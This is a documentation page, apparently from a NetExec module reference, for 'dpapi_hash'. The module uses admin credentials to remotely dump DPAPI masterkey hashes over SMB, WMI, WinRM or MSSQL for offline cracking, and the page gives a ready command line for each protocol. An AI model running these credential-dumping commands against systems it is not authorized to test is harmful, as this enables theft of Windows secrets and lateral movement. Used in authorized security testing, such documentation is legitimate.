# `dpapi_hash`

> Remotely dump Dpapi hash based on masterkeys

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-credential-access">Cred access</span> <span class="nxc-badge nb-cat">Credential Dumping</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">wmi</span> <span class="nxc-badge nb-proto">winrm</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-key-variant: Credential access / looting |
| **Protocols** | `smb`, `wmi`, `winrm`, `mssql` |
| **Requires** | `admin-cred` |
| **Produces** | <span class="nxc-badge nb-prod-hot">hashes</span> |

!!! tip "When to use it"

    Extracts DPAPI masterkey hashes for offline cracking (feeds secretsdump-style DPAPI decryption).

!!! note "Opsec / footprint"

    Reads masterkey files remotely; admin share access required.

??? note "Module options (`-o KEY=value`)"

    | Option | Description |
    |---|---|
    | `OUTPUTFILE` | Output file to write hashes |

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M dpapi_hash -o OUTPUTFILE=<value>
    ```

=== "wmi"

    ```bash
    nxc wmi <target> -u <user> -p <pass> -M dpapi_hash -o OUTPUTFILE=<value>
    ```

=== "winrm"

    ```bash
    nxc winrm <target> -u <user> -p <pass> -M dpapi_hash -o OUTPUTFILE=<value>
    ```

=== "mssql"

    ```bash
    nxc mssql <target> -u <user> -p <pass> -M dpapi_hash -o OUTPUTFILE=<value>
    ```

Options: `OUTPUTFILE` — pass with `-o KEY=value`.

## See also

[`smb` protocol](../protocols/smb.md) · [`wmi` protocol](../protocols/wmi.md) · [`winrm` protocol](../protocols/winrm.md) · [`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/dpapi_hash.py` (38 lines)</small>
